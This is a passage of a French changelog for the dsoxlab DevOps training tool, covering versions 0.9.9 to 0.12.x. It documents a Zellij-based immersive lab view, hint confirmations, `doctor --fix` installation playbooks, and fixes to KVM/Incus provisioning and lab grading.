  suivie de son libellé. Dans un lab, `1` `2` `3` sont les vues et restent des
  onglets ; `4 Valider`, `g Guide`, `h Indice` et `? Aide` sont des actions et
  ne ressemblent plus à un quatrième onglet. La rangée tient sur une ligne dès
  46 colonnes : les libellés raccourcissent par paliers au lieu de passer à la
  ligne.
- **Les mêmes touches font sortir de la même façon partout.** `q` quitte depuis
  l'espace de formation, Alt+q revient à l'espace de formation depuis un lab, F10
  quitte, Esc revient d'un cran. Un lab lancé seul avec `--immersive` n'a pas
  d'espace de formation : Alt+q y quitte, et la barre du bas le dit. Les noms de
  panneaux ne promettent plus que F10.
- **Le petit espace de formation ressemble au grand** : même en-tête, et le bandeau
  du lab actif affiche le titre du lab au lieu de son identifiant. La
  confirmation nomme l'action et le lab en clair.
- **L'en-tête d'un lab affiche le titre du lab** plutôt que son identifiant. Le
  titre passe au plugin sous le nom `lab_title` : Zellij retire en silence un
  réglage de plugin nommé `title`, et l'en-tête retombait sur l'identifiant. Un
  test refuse désormais tout nom de réglage que Zellij réserve.

### Corrigé

- **Une page qui n'a pas pu se charger propose un geste.** Elle donne le code de
  sortie, `R` relance la commande, et la page nomme la commande à essayer dans
  le terminal.
- **La ligne « Dernier envoi » est traduite** : une date lisible et un mot
  (`envoyé`, `déjà à jour`, `refusé`) au lieu d'un symbole seul.
- **Plus de trait parasite après l'adresse du guide**, qui passait pour un
  curseur ; la ligne indique qu'un clic la copie.

## [0.12.1] - 2026-12-09

### Ajouté

- **Les indices depuis le panneau Zellij, avec confirmation.** `h` (ou le bouton
  Indice) demande d'abord au moteur ce que coûte le prochain indice et l'affiche
  dans une fenêtre : « Cet indice coûte 5 pts. Déjà dépensé : 0 pts. Voulez-vous
  vraiment le voir ? ». Seul `o` / `y` (ou le bouton Oui) le révèle et le facture ;
  Entrée, Échap, `n` ou toute autre touche annulent sans rien facturer. `hint --json`
  révèle le prochain indice en document JSON (`schema` 1 : `state` `revealed`,
  `position`, `total`, `cost`, `spent`, `text`) et `hint --info --json` l'annonce
  seulement (`state` `available`), sans rien écrire dans la base de progression.
  `all_used`, `none` et `not_exercise` disent pourquoi il n'y a rien à révéler.
  Le `dsoxlab hint` en texte est inchangé.
- **F9 ouvre un second terminal dans l'espace Zellij**, flottant, avec le même
  répertoire et la même connexion SSH que le terminal du lab.
- **`DSOXLAB_IMMERSIVE_MOUSE=0` rend la souris à la console** : sa sélection et
  son clic droit pour coller refonctionnent.
- **Un avertissement sous WSL sans le Terminal Windows**, dont la console standard
  affiche les emoji en carrés.
- **`doctor` contrôle Zellij, et `doctor --fix --clients` l'installe.** Zellij
  ne sert qu'à `--immersive` : le contrôle est informatif, jamais requis. Aucun
  dépôt de base de Debian ou d'Ubuntu ne le propose (rien sur Ubuntu 24.04) :
  `--fix` télécharge la release éprouvée avec dsoxlab (0.45.1), contrôle sa
  somme SHA256 (celle du fichier de la release porte sur le binaire extrait, pas
  sur l'archive) et l'installe dans `~/.local/bin`, sans `sudo`. Un zellij
  installé là mais absent du `PATH` est signalé comme tel, pas comme « absent ».

### Modifié

- **Le panneau du cours défile par écrans.** Page Up/Down, Espace ou `b` avancent
  d'un écran moins deux lignes (dix lignes fixes avant), la molette de trois lignes
  par cran, `j` et `k` d'une ligne.
- **Les emoji sont retirés de la prose du panneau du cours**, et le bouton de
  collage ne dessine plus `⏎` : les deux s'affichaient en carrés dans certaines
  consoles. Les blocs de code et le code en ligne gardent tous leurs caractères.

### Corrigé

- **Zellij 0.46 ouvrait un écran d'installation au premier démarrage**, qui gardait
  le focus alors que les touches de l'espace étaient effacées : rien ne pouvait le
  fermer. L'espace coupe désormais cet écran, les notes de version et les
  infobulles.

## [0.12.0] - 2026-12-09

### Ajouté

- **`run --immersive` et `start --immersive`.** Ouvre le lab dans un espace
  Zellij : le cours et le challenge dans un panneau latéral, le terminal du lab
  à côté (SSH sur la cible, ou le répertoire de travail local pour un lab
  shell). Demande `zellij` dans le PATH ; sans lui, la session ordinaire est
  utilisée.
- **`dsoxlab resume`.** Se reconnecte au dernier lab préparé sans rejouer son
  setup : le travail en cours et les services du lab restent tels quels. Refus
  (code 2) quand il n'y a rien à reprendre, par exemple après `clean`, `reset`
  ou `destroy`, qui invalident d'abord le marqueur.
- **L'onglet Résultats lit l'historique enregistré.** `scores --lab ID --ui` écrit
  une vue filtrée selon la politique du lab : dernière tentative et ses critères,
  meilleur score, courbe des notes. Pour une épreuve, le verdict et rien d'autre.
  Le plugin l'affiche à l'ouverture de l'onglet, sans nouvelle validation, et la
  relit après chaque validation.
- **Lecteur Markdown dans le panneau Zellij.** `course` et `challenge` gagnent
  `--json`, un document versionné (`schema` 1 : Markdown source, sommaire,
  section courante et position, adresse du guide validée). `course --json` sert le cours entier,
  ou la section où l'on s'est arrêté quand l'auteur l'a découpé dans un
  `course.yaml` (les titres seuls ne le découpent jamais ; `--all` force le
  cours entier) ; `--next`
  s'arrête à la dernière section. Le plugin met le document en forme lui-même : titres, listes imbriquées, styles en ligne, code dans un
  cadre titré avec une coloration légère, tableaux dont les cellules passent à
  la ligne, citations et encadrés GFM (Note, Astuce, Important, Attention,
  Danger), à toute largeur de panneau.
- **Copie du code depuis le panneau Zellij.** Un clic sur une ligne de code la
  copie, un glissé sur plusieurs lignes les copie (la sélection défile aux bords
  et ne sort pas de son bloc), un clic sur le cadre d'un bloc le copie en entier, un clic sur du code dans le texte copie cet extrait. Chaque bloc porte un bouton copier et un bouton coller sur son bord haut ; `v` ou le bouton Coller écrit le texte copié dans le panneau terminal de la session sans le lancer (plusieurs lignes partent en un seul collage protégé) et lui donne le focus : Entrée le lance.
  Un `$ ` de début de ligne n'est pas copié. La sélection est surlignée et le
  cadre indique le nombre de lignes. Un cours en sections gagne les boutons
  précédent/suivant et les touches `p` / `n`.
- **Sommaire, recherche et filtre des critères dans le panneau Zellij.** `s`
  ouvre un sommaire construit avec les titres du document (clic ou Entrée pour y
  aller) ; `/` cherche dans le document sans tenir compte de la casse, avec
  toutes les occurrences surlignées, un compteur `k/n` sur le cadre, Entrée pour
  la suivante, ↑ pour la précédente et Esc pour fermer. Dans l'onglet Résultats,
  `f` fait défiler les critères : tous, à reprendre, non évalués.
- **Tableau de résultats.** Une validation montre chaque critère avec un
  symbole et une couleur (satisfait, non satisfait, non évalué, sauté),
  l'observation du moteur sous les échecs, et un `teardown_error` en note
  plutôt qu'en libellé. Rien n'est affiché quand le moteur retient les
  détails (épreuve).
- **Bouton Guide** (`g`) : lance `dsoxlab guide --open` sur l'hôte, donc l'URL
  est validée par le moteur. L'adresse s'affiche si aucun navigateur n'est
  disponible. Le bouton disparaît dès que le moteur a retenu des détails.

### Corrigé

- Un lien hypertexte ou un titre de fenêtre dans la sortie d'une commande
  laissait sa charge visible (une ligne parasite sous l'en-tête). Les séquences
  sont maintenant retirées avec leur charge.

### Modifié

- **`--immersive` n'exige plus `DSOXLAB_ZELLIJ_PLUGIN`.** Le plugin Zellij est
  compilé depuis les sources et `Cargo.lock` (`scripts/embarquer-plugin.py`)
  pendant la construction de la roue, et livré dans le paquet. Il n'est jamais
  commité ni téléchargé à l'exécution. `DSOXLAB_ZELLIJ_PLUGIN` garde la
  priorité quand elle est posée, pour essayer une version locale. Depuis un
  clone des sources sans cette étape, le plugin est absent et la disposition
  immersive ordinaire est utilisée.
- **L'espace s'ouvre sur le cours.** Les boutons sont Cours, Challenge et
  Résultats, puis Valider. Le texte est mis en page à la largeur du panneau au
  lieu d'être coupé deux fois, et une barre d'état en bas liste les touches
  (`Alt+q` quitte, `F7`/`F8` changent de panneau).

## [0.11.7] - 2026-12-02

### Corrigé

- **Le catalogue `ardoise` est listé par `dsoxlab catalog list`.** Son
  dépôt est devenu public avec six labs, et manquait au manifeste des
  catalogues installables.
- **Un catalogue sans bloc `infra:` ne reçoit plus `kvm` comme provider.**
  `kvm` était le défaut même quand le `meta.yml` ne déclarait aucun bloc
  `infra:`, c'est-à-dire pour un catalogue dont aucun lab ne monte de machine
  (tous les labs en `shell`, comme une salle de formation sous WSL2). `doctor`
  listait alors « virsh/KVM », « incus » et l'accès sortant aux dépôts
  d'images en facultatif, sur des postes qui n'hébergeront jamais de VM. Un
  tel catalogue n'a désormais aucun provider, et `doctor` ne liste que ce que
  ses labs utilisent. Le défaut `kvm` ne change pas pour un bloc `infra:` qui
  omet `provider` : aucun catalogue qui déclare son infrastructure ne change
  de comportement. `read_terraform_outputs()` rend `None` pour ce catalogue
  (rien n'y a jamais été provisionné) au lieu de lever `ProviderUnresolved` :
  le `conftest.py` d'un catalogue nomme alors l'hôte absent, comme avant.
- **`reset` attend la machine avant de rejouer le setup d'un lab
  `snapshot_required`.** Le retour au point de reprise arrête la machine puis
  la redémarre, et `virsh start` rend la main avant que sshd écoute.
  `setup.yaml` partait aussitôt et échouait en `UNREACHABLE` (« Connection
  refused »), selon le minutage : le test de livraison passait sur une branche
  et échouait sur `main`. `reset` attend désormais SSH comme `provision`, et
  nomme l'hôte resté muet s'il ne répond jamais.

## [0.11.6] - 2026-12-02

### Corrigé

- **`start` n'échoue plus sur le socle du catalogue pour un hôte que le lab
  n'utilise pas.** `start` ne provisionne que les hôtes du lab, mais le socle
  (`infra.bootstrap`) se jouait sur l'inventaire du dépôt entier. L'adresse
  d'un hôte se déduit de sa position dans le `meta.yml` : un hôte déclaré et
  jamais créé figurait donc dans cet inventaire, le socle sortait en
  `UNREACHABLE`, et `start docker-premier-conteneur` s'arrêtait à l'étape 3/4
  sur `docker-client.lab`. Le socle ne se joue plus que sur les hôtes que ce
  provisionnement a rendus prêts, ceux-là mêmes qu'il retient comme servis.
- **`destroy --optional-hosts` ne crée plus les hôtes communs jamais
  provisionnés** (#407). Il retire les hôtes optionnels par un `apply` sans
  cible, et cet `apply` listait toujours tous les hôtes communs : après un
  `start` qui n'avait monté que les hôtes d'un lab, il créait les autres (trois
  machines et 10 Go de RAM sur le catalogue Kubernetes). Il ne garde plus que
  les hôtes communs présents dans le state Terraform. Un state illisible garde
  l'ancien comportement, faute de savoir ce qui existe.

### Tests

- **Le test de livraison joue des situations, plus seulement des commandes.**
  Un second hôte commun qu'aucun lab n'utilise, `start` sur une infrastructure
  jamais provisionnée, `destroy --optional-hosts` juste après, `run` qui monte
  un hôte optionnel sur une infrastructure déjà debout, les refus de `use` sans
  contexte modifié, un contexte périmé, des labs inconnus, un catalogue cassé
  pour `validate-structure`, et le verrou tenu par une autre commande (code 7).

## [0.11.5] - 2026-12-02

### Corrigé

- **Le FQDN d'une machine ne double plus son domaine sur `kvm` et `incus`**
  (#413). Les noms du `meta.yml` portent déjà leur domaine
  (`alma-rhcsa-1.lab`), et les templates cloud-init ajoutaient `.lab` une
  seconde fois : `hostname -f` répondait `alma-rhcsa-1.lab.lab`, `/etc/hosts`
  portait ce nom, et sur AlmaLinux `hostname` lui-même. Le FQDN vaut désormais
  le nom déclaré ; `outscale`, qui passe un nom court, reçoit toujours `.lab`.
  Une machine existante garde son nom jusqu'à sa recréation (`dsoxlab destroy`
  puis `dsoxlab provision`). Mesuré le 2026-12-02 avec Debian 13 et
  AlmaLinux 10, sur kvm et sur incus.
- **`provision` n'échoue plus sur une pile `kvm` montée avant un changement de
  cloud-init.** La copie du disque cloud-init dans le pool ne pouvait pas être
  mise à jour (`Update Not Supported: storage volumes cannot be updated`) :
  après toute modification d'un template, 0.9.12 comprise, chaque
  `provision` rejoué sortait en 4. Une machine en place garde désormais le
  seed de sa création, que cloud-init ne lit qu'au premier démarrage. Mesuré
  le 2026-12-02 : code 4 avant, 0 après, sur une pile provisionnée en 0.11.3.
- **`ansible-galaxy` se trouve aussi à côté de dsoxlab.** `uv tool install
  dsoxlab` ne met que `dsoxlab` dans le PATH, et la 0.11.4 cherchait déjà
  `ansible-playbook` dans l'environnement de l'outil, mais pas
  `ansible-galaxy`. Sur un poste sans autre Ansible, `doctor` marquait les
  collections du catalogue « non mesurées », et la commande qu'il proposait
  n'existait pas. `doctor` les mesure désormais, et `--fix` comme la commande
  affichée passent par l'`ansible-galaxy` installé avec dsoxlab. Mesuré le
  2026-12-02 sur Ubuntu 24.04 sans Ansible dans le PATH : trois collections
  manquantes trouvées sur le catalogue Linux, là où la 0.11.4 ne mesurait rien.
- **`dsoxlab use` accepte les sections que portent les labs, et refuse les
  autres.** Il comparait la valeur aux identifiants des sections du
  `meta.yml`, alors que `list-labs`, `progress` et `next` filtrent sur le
  champ `section` du lab (par défaut `repo.category`) et sur son `level`.
  Dans un catalogue dont les labs ne déclarent pas `section`,
  `dsoxlab use <catégorie>` était refusé alors que c'est la seule valeur qui
  filtre, et un identifiant de section du `meta.yml` était accepté puis
  vidait le catalogue. Un niveau qu'aucun lab de la section ne porte est
  désormais refusé lui aussi, avec la liste des vrais niveaux. Trouvé par le
  test de livraison le 2026-12-02.
- **`next` distingue un contexte trop étroit d'un catalogue vide.** Avec un
  contexte actif qu'aucun lab ne satisfait, il répondait « Ce catalogue ne
  contient aucun lab » et renvoyait vers `doctor`. Il nomme maintenant le
  contexte et propose `dsoxlab use --reset`.
- **`doctor --strict` ne sort plus en 10 sur toute machine `incus`.** Le
  disque du pool de stockage Incus n'était jamais mesuré : le contrôle des
  ressources restait « non mesuré » quoi qu'on fasse. Il se lit désormais
  dans `incus storage info --bytes`, comme le pool libvirt sur `kvm`. Mesuré
  le 2026-12-02 avec incus 7.2 (pool zfs) : `doctor --strict` sort en 0.
- **Un HOME long ne rend plus toutes les machines injoignables.** Ansible
  place ses sockets SSH dans `~/.ansible/cp`. Au-delà d'environ 70 caractères
  de HOME, le chemin dépasse les 107 octets d'un socket Unix, et chaque hôte
  sortait en `UNREACHABLE`, ce qui se lit comme une panne réseau. dsoxlab
  prend alors un dossier court et privé (`$XDG_RUNTIME_DIR/dsoxlab-cp`), sauf
  si `ANSIBLE_SSH_CONTROL_PATH_DIR` ou `ANSIBLE_SSH_CONTROL_PATH` est posé.
- **`infra origin --json` sort en 1 quand il ne trouve rien**, comme la
  sortie texte. Un appelant automatisé lisait un résultat vide comme un
  succès.
- **Un hôte qui démarre encore renvoie vers `dsoxlab infra status`.** Le
  conseil citait `dsoxlab status`, qui donne l'état d'un lab, et accusait
  cloud-init même après un `infra stop` puis un `infra start`, bien après la
  fin de cloud-init. Sur incus, où dsoxlab ne lit pas l'état de la machine,
  il affirmait qu'aucune machine ne portait l'adresse, comme si elle
  n'existait pas.

### Ajouté

- **Un test de livraison, exigé avant chaque version.**
  `scripts/e2e-livraison.py` installe la roue comme un apprenant (HOME neuf,
  aucun Ansible dans le PATH) et joue toutes les commandes de dsoxlab sur un
  catalogue de test (`tests_livraison/`), machines comprises, sur kvm et
  incus. Une commande qu'aucune étape ne joue le fait échouer. Deux verrous
  l'imposent : le workflow de release ne construit rien si le commit tagué ne
  porte pas le statut vert `dsoxlab/livraison` que pose le test, et un garde
  local avant push (`python3 scripts/garde-tag.py --installer`) refuse un tag
  de version plus tôt, en donnant la commande à lancer. La plupart des corrections
  ci-dessus viennent de ses premières exécutions.

## [0.11.4] - 2026-12-01

### Corrigé

- **`doctor --strict` n'échoue plus quand aucun provider ne peut tourner sur
  le poste.** Sur un catalogue qui ne propose que des hyperviseurs locaux
  (`kvm`, `incus`), sur un poste sans `/dev/kvm`, `--strict` sortait en 9 : il
  réclamait un choix de provider impossible, Terraform et les collections
  Ansible du catalogue, alors que les labs shell du catalogue étaient
  jouables. Les lignes du provider et de la virtualisation matérielle passent
  dans « À savoir », et rien de propre aux labs VM n'est requis. Mesuré le
  2026-12-01 dans une VM Incus sans virtualisation imbriquée, sur le
  catalogue Kubernetes : code 9 avant, 0 après. Un provider déjà fixé, par le
  catalogue ou par `dsoxlab use --provider`, garde son échec requis.

- **`doctor --fix` n'installe plus KVM sur un poste qui ne peut pas le faire
  tourner.** Sans `/dev/kvm` (WSL2, VM sans virtualisation imbriquée), le
  diagnostic ne demandait plus KVM depuis la 0.11.3, mais le plan de `--fix`
  ajoutait encore « Installer libvirt et QEMU » et passait les composants
  `kvm`, `efi`, `groupes` et `pool` au playbook du poste. Le plan suit
  désormais le diagnostic. Mesuré dans une VM Incus sans vmx, sur le catalogue
  Linux : le plan passe de 5 à 4 étapes, et les composants du playbook de
  `git, kvm, efi, groupes, pool, terraform` à `git, terraform`. Un poste qui a
  `/dev/kvm` garde le socle KVM dans son plan, comme avant.

- **Un lab joue son `setup.yaml` dès `uv tool install dsoxlab`.**
  `ansible-core` est installé dans l'environnement de l'outil, mais uv n'expose
  que la commande `dsoxlab` : `ansible-playbook` n'était pas dans le PATH. Un
  lab shell avec un `setup.yaml` échouait alors au `run`, avec un message qui
  parlait d'« un lab vm ». dsoxlab prend maintenant l'`ansible-playbook`
  installé avec lui quand le PATH n'en a pas. Un `ansible-playbook` du PATH
  reste prioritaire. Le message dit désormais « un lab ». Mesuré le 2026-12-01
  sur une Ubuntu 24.04 neuve.

## [0.11.3] - 2026-11-27

### Corrigé

- **Un critère qui n'a pas pu être évalué dit pourquoi.** Quand une fixture de
  test échouait sur un message écrit par l'auteur du lab (`pytest.fail`, ou une
  assertion avec message), `check` affichait seulement « non évalué :
  vérification impossible ». Le message était enregistré, puis jeté. Il suit
  désormais la politique d'affichage du lab, comme un critère raté : entier en
  `full`, première ligne en `first-line`, rien en `verdict`. La ligne dit alors
  « non évalué : la préparation du test a échoué », avec la cause en dessous.
  Sans message de l'auteur, rien ne change, et le texte d'une exception
  technique ne s'affiche jamais. Sur `terraform-dsoxlab-training`, 63 des 68
  tentatives bloquées avaient un critère non évalué sans cause à l'écran.
- **`doctor` n'impose plus KVM.** Un hyperviseur local qui marche déjà passe
  avant un hyperviseur à installer. Pour KVM, « marche » demande aussi l'accès
  en lecture et écriture à `/dev/kvm`. Quand rien n'est installé, KVM reste le
  premier choix. KVM est écarté sur une architecture que ses images ne servent
  pas. Sans `/dev/kvm` (WSL, VM sans virtualisation imbriquée), seul un provider
  distant déclaré est proposé. S'il n'y en a pas, `doctor` ne recommande rien :
  l'étape provider dit pourquoi, et l'étape de virtualisation matérielle passe
  en requis. Avant, un tel poste recevait 10 étapes, dont l'installation de
  libvirt et QEMU pour rien ; il en reçoit 4, et `--fix` ne lance aucune des
  deux (#411).

## [0.11.2] - 2026-11-24

### Corrigé

- **Un catalogue généré ne note plus le poste de l'apprenant.** Le `conftest.py`
  de `dsoxlab new catalog` n'avait pas de fixture `host` : le test d'un lab `vm`
  prenait celle de testinfra, qui vise le poste local quand aucun hôte n'est
  donné. `host` est maintenant la machine cible du lab ; un lab `shell` garde le
  poste local. Les catalogues créés avant doivent copier la fixture.
- **`new catalog` et `new lab` écrivent de l'anglais dans les fichiers de base.**
  `meta.yml` et `lab.yaml` portaient du français, que le contrat place dans
  `meta.fr.yml` et `lab.fr.yaml`.
- **L'aide de `hint` et de `check` décrit le vrai calcul.** Un indice réduit le
  maximum atteignable, avant d'appliquer la part de tests réussis ; il n'est pas
  déduit du score final. Le calcul ne change pas.
- La suite de tests ne dépend plus d'un docker installé, ni du nom du compte qui
  la joue.

## [0.11.1] - 2026-11-24

### Corrigé

- **Les tests et les playbooks d'un lab suivent la langue choisie par
  l'apprenant.** Avec `dsoxlab use --lang fr`, ou une locale française,
  l'interface était en français et les messages d'échec de `check` restaient en
  anglais : seul `DSOXLAB_LANG` posé à la main leur parvenait. dsoxlab transmet
  désormais la langue qu'il a retenue, par `DSOXLAB_LANG`, à pytest et aux
  playbooks qu'il joue.
- **`start` juge les prérequis du lab qu'il démarre, plus ceux de tout le
  catalogue.** Sur un clone neuf, le premier lab `shell` d'un catalogue qui a
  aussi des labs `vm` était refusé faute de provider d'infrastructure et de clé
  SSH du catalogue, dont il ne se sert pas. De même, un lab sans
  `runtime.services` n'exige plus docker parce qu'un autre lab en déclare.
  `doctor` lancé seul continue de porter sur tout le catalogue.

## [0.11.0] - 2026-11-21

### Ajouté

- **`infra stop`, `infra pause` et `infra start` : arrêter les machines d'un
  catalogue sans les détruire** (issue #405). dsoxlab savait créer les machines
  (`provision`) et les supprimer avec leurs disques (`destroy`), mais pas les
  arrêter : rendre la mémoire de l'hôte demandait une boucle `virsh` écrite à
  la main, ou un `destroy` suivi d'un `provision` complet.
  - `infra stop` arrête proprement les systèmes invités et attend qu'ils
    soient éteints (120 s par défaut, `--timeout`). Les disques restent, la
    mémoire est rendue. Une machine encore en marche après le délai est
    signalée et la commande sort en 1 ; `--force` coupe alors son
    alimentation (`virsh destroy`, `incus stop --force`), sans rien supprimer.
  - `infra pause` gèle les machines : le CPU est rendu, pas la mémoire.
  - `infra start` relance les machines arrêtées et reprend les machines gelées.
  - Seuls les hôtes que ce `meta.yml` déclare (communs et optionnels) et qui
    existent sont visés, jamais une autre machine de l'hyperviseur. On nomme
    les machines avec `--host` (répétable, FQDN ou nom court comme `web` pour
    `web.lab`), ou on les vise toutes avec `--all` : une commande nue est
    refusée, car éteindre tout le parc se demande. Relancer la même commande
    ne fait rien de plus.
  - `kvm` et `incus` seulement : `outscale` n'a pas d'hyperviseur local et
    est refusé avec le code 2. Un hyperviseur qui ne répond pas sort en 1, et
    n'est jamais présenté comme « aucune machine ».

## [0.10.1] - 2026-11-19

### Corrigé

- **Une VM Incus démarre après `doctor --fix`.** Le playbook du poste installait
  le seul paquet `incus`, qui fait tourner des conteneurs : la première VM
  refusait de démarrer (« Neither mkisofs nor genisoimage could be found »),
  alors que `doctor` venait d'annoncer Incus « fait, revérifié ». Il installe
  désormais aussi `genisoimage`, `qemu-system-x86` et `ovmf`, et le remède
  affiché dit les mêmes paquets.
  Et `doctor` vérifie l'outil ISO dès qu'Incus répond, même sans catalogue :
  le démon répondait, et rien ne voyait qu'aucune VM ne pourrait démarrer.
- **Sans catalogue, `doctor` prépare le poste de `dsoxlab vm`.** Dès qu'un
  hyperviseur local répond, Terraform et la ligne `Include` de
  `~/.ssh/config` sont requis : `doctor --fix` les pose, au lieu de laisser
  `vm create` découvrir après coup que `ssh <nom>.lab` ne marchera pas.

## [0.10.0] - 2026-11-19

### Ajouté

- **Une VM en une commande, sans `meta.yml` : `dsoxlab vm`** (#401).
  `dsoxlab vm create essai` crée une VM et rend la main quand elle répond en
  SSH ; `dsoxlab vm ssh essai` s'y connecte ; `vm list` les montre ;
  `vm destroy essai` la retire avec tout ce qui a été créé pour elle. Aucune
  option n'est obligatoire (Ubuntu 24.04, 2048 Mo, 2 vCPU, 20 Go, sur kvm s'il
  est là, sinon incus), et `--distro`, `--ram`, `--cpu`, `--disk`,
  `--extra-disk` et `--provider` changent ces valeurs. dsoxlab écrit lui-même
  la stack d'un seul hôte qu'il fallait écrire à la main
  (`docs/infra-only.fr.md`), sous `~/.local/share/dsoxlab/vms/<nom>/`, choisit
  un sous-réseau libre entre `10.10.100.0/24` et `10.10.199.0/24` (routes du
  poste, réseaux libvirt et Incus éteints compris), puis appelle le même
  `provision`. Un nom déjà pris, ou déjà porté par une machine de
  l'hyperviseur, est refusé avant toute création. `vm destroy` n'efface les
  fichiers de la VM que si la destruction a réussi : ce dossier reste sinon la
  seule poignée sur une VM restée debout.

## [0.9.12] - 2026-11-19

### Corrigé

- **Une machine Ubuntu reçoit ses paquets même quand `archive.ubuntu.com` ne
  répond plus.** Ce serveur et `security.ubuntu.com` sont tenus par Canonical
  et tombent ensemble : le 2026-11-19, deux fois dans la journée, ils ne
  répondaient plus en HTTP alors que le ping passait. cloud-init n'installait
  alors aucun paquet, et tout `setup.yaml` qui passe par apt échouait sur une
  machine annoncée prête. Le cloud-init Ubuntu essaie désormais, depuis la
  machine et au premier démarrage, `archive.ubuntu.com` puis des miroirs
  nationaux officiels hébergés hors de Canonical (`fr`, `de`, `nl`, `ch`), et
  fait passer les sources des paquets et de sécurité sur le premier qui
  répond. Le miroir retenu est noté dans `/var/lib/dsoxlab/miroir-apt`. Si
  aucun ne répond, rien n'est touché. Les machines déjà provisionnées ne
  changent pas : il faut les recréer.

## [0.9.11] - 2026-11-19

### Corrigé

- **Pas de note pour un lab que `dsoxlab clean` a défait.** `clean` remet la
  machine dans l'état dont les autres labs ont besoin, et cet état peut
  ressembler à la solution : sur `k8s-installer-kubectl`, il réinstalle le
  kubectl du socle, si bien que `clean` puis `check` donnait 83/100 sans aucun
  travail. `check` et `submit` refusent désormais un lab nettoyé (code de
  sortie 2) tant que `dsoxlab run` ou `dsoxlab reset` ne l'a pas relancé. Un
  lab jamais nettoyé reste notable.
- **Quitter le pager laisse la page à l'écran, y compris avec un
  `PAGER=less` réglé pour tout le système.** La 0.9.10 n'ajoutait `-F` et `-X`
  que si ni `DSOXLAB_PAGER` ni `PAGER` n'étaient posés, et laissait intact un
  pager choisi par l'utilisateur. Or `PAGER=less` est réglé pour tout le
  système sur bien des machines, dont celle qui avait signalé le défaut : la
  page s'effaçait encore au `q`. dsoxlab ajoute désormais `-F` et `-X` à
  `less` quelle que soit son origine, sauf s'ils y sont déjà, et seul
  `DSOXLAB_PAGER`, réglé exprès pour dsoxlab, est pris tel quel (#396).

## [0.9.10] - 2026-11-19

### Corrigé

- **`dsoxlab course` affiche tout le cours.** Il découpait le cours selon ses
  titres et n'en servait qu'une section à la fois : un cours de onze sections
  demandait de relancer `--next` dix fois, alors qu'un cours fait d'exercices
  se lit d'un trait, chaque exercice s'appuyant sur le précédent. Le cours
  entier est désormais le défaut ; `--section`, `--next` et `--prev` servent
  toujours une section à la fois et retiennent la position. `--all` est gardé,
  pour les scripts (#396).
- **Quitter le pager laisse la page à l'écran.** `less` affichait le cours dans
  l'écran secondaire du terminal et l'effaçait au `q` : l'apprenant perdait la
  commande qu'il allait taper. Sans `DSOXLAB_PAGER` ni `PAGER`, dsoxlab lance
  désormais `less -RFX` : `-X` laisse dans le terminal ce qui a été lu, `-F`
  rend la main tout de suite si tout tient sur un écran. Un pager choisi par
  l'utilisateur ne reçoit que `-R`, comme avant (#396).

## [0.9.9] - 2026-11-19

### Corrigé

- **`doctor --fix` n'échoue plus sur une machine neuve dont l'index APT est
  vide.** Son playbook était généré à partir des commandes qu'affiche
  `doctor`, et plusieurs d'entre elles (`git`, libvirt, OVMF, Incus) lançaient
  `apt install` sans rafraîchir l'index d'abord : sur une image cloud neuve ou
  un WSL fraîchement installé, la première installation s'arrêtait sur « No
  package matching 'git' is available ». Le poste est désormais préparé par
  **un seul playbook statique livré avec dsoxlab**
  (`templates/ansible/poste.yml`), écrit avec les modules d'Ansible, qui
  rafraîchit l'index APT avant la première installation et après l'ajout de
  chaque dépôt. dsoxlab ne génère plus aucune commande d'installation : il
  passe seulement à ce playbook la liste des composants et votre compte
  (brief de la PR #392).
- **Un seul passage de `--fix` suffit.** Le pool libvirt, les groupes de
  virtualisation et le firmware EFI attendent libvirt : ils n'étaient pas
  encore « à faire » au départ de `--fix`, et il fallait le relancer. Dès que
  le playbook part, il applique désormais tout le profil ; chaque tâche étant
  idempotente, ce qui est déjà en place n'est pas modifié.
- **La sortie du playbook est courte.** La sortie d'Ansible ne défile plus :
  une barre nomme la tâche en cours, et seules s'écrivent les tâches qui
  changent quelque chose, ou qui échouent, avec le message d'Ansible. Un
  second passage sur une machine conforme n'écrit rien. Votre mot de passe
  sudo est demandé une fois par dsoxlab, seulement si sudo en exige un, et
  remis à Ansible en mémoire, jamais en argument ni dans un fichier.
- **Une machine préparée avec les commandes de la 0.9.8 est réparée, plus
  bloquée.** Ces commandes écrivaient `/etc/apt/sources.list.d/hashicorp.list`
  avec une clé passée par `wget` et `gpg --dearmor`. Sur une machine sans
  `wget` (l'image cloud de Debian 13), le fichier de clé restait vide, apt
  refusait le dépôt (« is not signed »), et chaque `apt update` suivant
  échouait. Le playbook remplace désormais ce fichier par un
  `hashicorp.sources` au format deb822, qui embarque sa clé. Un dépôt que
  dsoxlab n'a pas écrit n'est jamais touché.
- **Le Docker de la distribution est remplacé proprement.** Sur une machine
  qui avait le `docker.io` d'Ubuntu, installer `docker-ce` par-dessus laissait
  l'ancien `docker.socket` chargé : le nouveau `dockerd` s'arrêtait aussitôt
  (« no sockets found via socket activation ») et Docker finissait en
  `failed`. Comme le dit la documentation de Docker, le playbook retire
  désormais d'abord les paquets de la distribution (`docker.io`, `containerd`,
  `runc`…, sans purge : les images de `/var/lib/docker` restent), puis relance
  le socket et le service.

- **Un seul énoncé par lab, dans `challenge/README.md`, et `scenario.md` quitte
  le contrat.** `dsoxlab challenge` ne lisait que `challenge/README.md`, absent
  de 229 labs de six catalogues (dont les 156 labs Kubernetes) : pour eux, la
  commande n'affichait qu'un avertissement. Signalé par un lecteur
  (blog-roadmap#198). Un lab n'a plus qu'un énoncé : `challenge/README.md` et
  `README.fr.md` portent la situation, la mission et la façon de la valider, et
  `scenario.md`, qui portait la situation à côté, disparaît.
  `validate-structure` exige `challenge/README.md` et **refuse `scenario.md`** ;
  `dsoxlab course` affiche le cours (`README.md`) et
  `dsoxlab challenge` l'énoncé, jamais les deux ;
  `dsoxlab new lab` écrit l'énoncé en anglais et en français, avec une tâche
  notée qui correspond au test généré. Le lab de démonstration suit la même
  disposition. **Les catalogues doivent migrer** : un lab qui garde
  `scenario.md` échoue à `validate-structure` à partir de cette version.

Testé sur des VM Incus, depuis plusieurs états de départ : Ubuntu 24.04 (image
telle quelle, machine neuve, machine préparée avec les commandes de la 0.9.8,
`docker.io` et Incus de la distribution déjà en place), Debian 13 (machine
neuve, machine préparée avec les commandes de la 0.9.8) et AlmaLinux 10
(machine neuve, Incus sauté avec un message). À chaque fois, un seul passage
de `--fix` installe tout, et un second ne change rien.

### Ajouté

- **`doctor --fix --all`** installe tous les composants pris en charge : le
  socle KVM, Docker et Incus (comme `--clients`), plus Terraform, Ansible et
  ses collections. `--clients` et `--all` sont des profils de `--fix` : sans
  lui, ils s'arrêtent désormais en erreur au lieu de ne rien faire en silence.

